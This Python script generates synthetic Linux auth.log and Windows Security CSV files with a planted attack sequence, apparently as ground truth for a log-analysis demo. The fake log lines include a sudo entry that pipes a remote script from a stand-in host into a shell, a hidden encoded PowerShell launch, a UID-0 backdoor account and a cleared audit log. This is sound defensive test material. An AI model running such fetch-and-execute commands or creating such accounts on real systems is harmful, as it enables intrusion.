"""Generates two SYNTHETIC demo logs with a known attack story, so the demo has ground truth:
  samples/demo_auth.log            Linux auth.log: SSH brute force -> successful login -> sudo -> new admin user -> crontab
  samples/demo_windows_security.csv  Windows Event Viewer CSV export: password spray -> logon -> log cleared -> service install
Other sample logs are public data; see fetch_samples.sh.
"""
import csv
import random
from datetime import datetime, timedelta

random.seed(7)
t = datetime(2026, 11, 3, 8, 0, 0)
L = []


def log(proc, msg, pid=None, dt=None):
    global t
    t += dt or timedelta(seconds=random.randint(5, 90))
    pid = pid or random.randint(1000, 30000)
    L.append(f"{t.strftime('%b %d %H:%M:%S').replace(' 0', '  ', 1)} web01 {proc}[{pid}]: {msg}")


users = ["alice", "bob", "deploy"]
good_ips = ["10.0.4.21", "10.0.4.37", "10.0.4.52"]
for _ in range(300):  # normal day
    r = random.random()
    u, ip = random.choice(users), random.choice(good_ips)
    if r < 0.35:
        p = random.randint(1000, 30000)
        log("sshd", f"Accepted publickey for {u} from {ip} port {random.randint(40000, 65000)} ssh2: RSA SHA256:abc{random.randint(100,999)}", p)
        log("sshd", f"pam_unix(sshd:session): session opened for user {u} by (uid=0)", p, timedelta(seconds=1))
    elif r < 0.55:
        log("CRON", "pam_unix(cron:session): session opened for user root by (uid=0)")
        log("CRON", "pam_unix(cron:session): session closed for user root", dt=timedelta(seconds=1))
    elif r < 0.65:
        log("sudo", f"   {u} : TTY=pts/0 ; PWD=/home/{u} ; USER=root ; COMMAND=/usr/bin/systemctl restart nginx")
    elif r < 0.72:
        log("sshd", f"Failed password for {u} from {ip} port {random.randint(40000, 65000)} ssh2")
    else:
        log("systemd-logind", f"Removed session {random.randint(100, 999)}.")
# attack: brute force from 203.0.113.45
atk = "203.0.113.45"
for i in range(120):
    u = random.choice(["root", "admin", "test", "oracle", "ubuntu", "deploy"])
    inv = "" if u in ("root", "deploy") else "invalid user "
    log("sshd", f"Failed password for {inv}{u} from {atk} port {random.randint(40000, 65000)} ssh2", dt=timedelta(seconds=random.randint(1, 3)))
log("sshd", f"Accepted password for deploy from {atk} port 51122 ssh2", 4444)
log("sshd", "pam_unix(sshd:session): session opened for user deploy by (uid=0)", 4444, timedelta(seconds=1))
log("sudo", "  deploy : TTY=pts/3 ; PWD=/tmp ; USER=root ; COMMAND=/bin/bash -c curl http://198.51.100.7/x.sh | sh")
log("useradd", "new user: name=svc-backup, UID=0, GID=0, home=/root, shell=/bin/bash")
log("usermod", "add 'svc-backup' to group 'sudo'")
log("crontab", "(root) REPLACE (root)")
for _ in range(80):
    log("CRON", "pam_unix(cron:session): session opened for user root by (uid=0)")
open("samples/demo_auth.log", "w").write("\n".join(L) + "\n")

# Windows Security CSV (columns as exported from Event Viewer > Save All Events As... CSV)
rows, t = [], datetime(2026, 11, 3, 9, 0, 0)


def ev(eid, task, msg, level="Information", dt=None):
    global t
    t += dt or timedelta(seconds=random.randint(10, 120))
    rows.append({"Level": level, "Date and Time": t.strftime("%m/%d/%Y %I:%M:%S %p"), "Source": "Microsoft-Windows-Security-Auditing",
                 "Event ID": eid, "Task Category": task, "Message": msg})


for _ in range(250):
    u = random.choice(["jsmith", "mlee", "kpatel", "svc_sql"])
    r = random.random()
    if r < 0.5:
        ev(4624, "Logon", f"An account was successfully logged on. Account Name: {u} Logon Type: 3 Source Network Address: 10.1.2.{random.randint(10, 60)}")
    elif r < 0.7:
        ev(4634, "Logoff", f"An account was logged off. Account Name: {u}")
    elif r < 0.8:
        ev(4625, "Logon", f"An account failed to log on. Account Name: {u} Failure Reason: Unknown user name or bad password. Source Network Address: 10.1.2.{random.randint(10, 60)}", "Information")
    else:
        ev(4688, "Process Creation", f"A new process has been created. Creator: {u} New Process Name: C:\\Windows\\System32\\svchost.exe")
for u in ["administrator", "jsmith", "mlee", "kpatel", "backup", "helpdesk", "guest", "scanner", "test", "svc_sql"] * 4:
    ev(4625, "Logon", f"An account failed to log on. Account Name: {u} Failure Reason: Unknown user name or bad password. Source Network Address: 198.51.100.23", dt=timedelta(seconds=2))
ev(4624, "Logon", "An account was successfully logged on. Account Name: helpdesk Logon Type: 10 Source Network Address: 198.51.100.23")
ev(4672, "Special Logon", "Special privileges assigned to new logon. Account Name: helpdesk Source Network Address: 198.51.100.23")
ev(4688, "Process Creation", "A new process has been created. Creator: helpdesk Process Command Line: powershell.exe -nop -w hidden -enc SQBFAFgA")
ev(4720, "User Account Management", "A user account was created. New Account: support_adm")
ev(4732, "Security Group Management", "A member was added to a security-enabled local group. Member: support_adm Group: Administrators")
ev(7045, "None", "A service was installed in the system. Service Name: WinUpdSvc Service File Name: C:\\Users\\Public\\upd.exe")
ev(1102, "Log clear", "The audit log was cleared. Account Name: helpdesk")
with open("samples/demo_windows_security.csv", "w", newline="") as f:
    w = csv.DictWriter(f, fieldnames=list(rows[0]))
    w.writeheader(); w.writerows(rows)
print(len(L), "auth lines;", len(rows), "windows events")
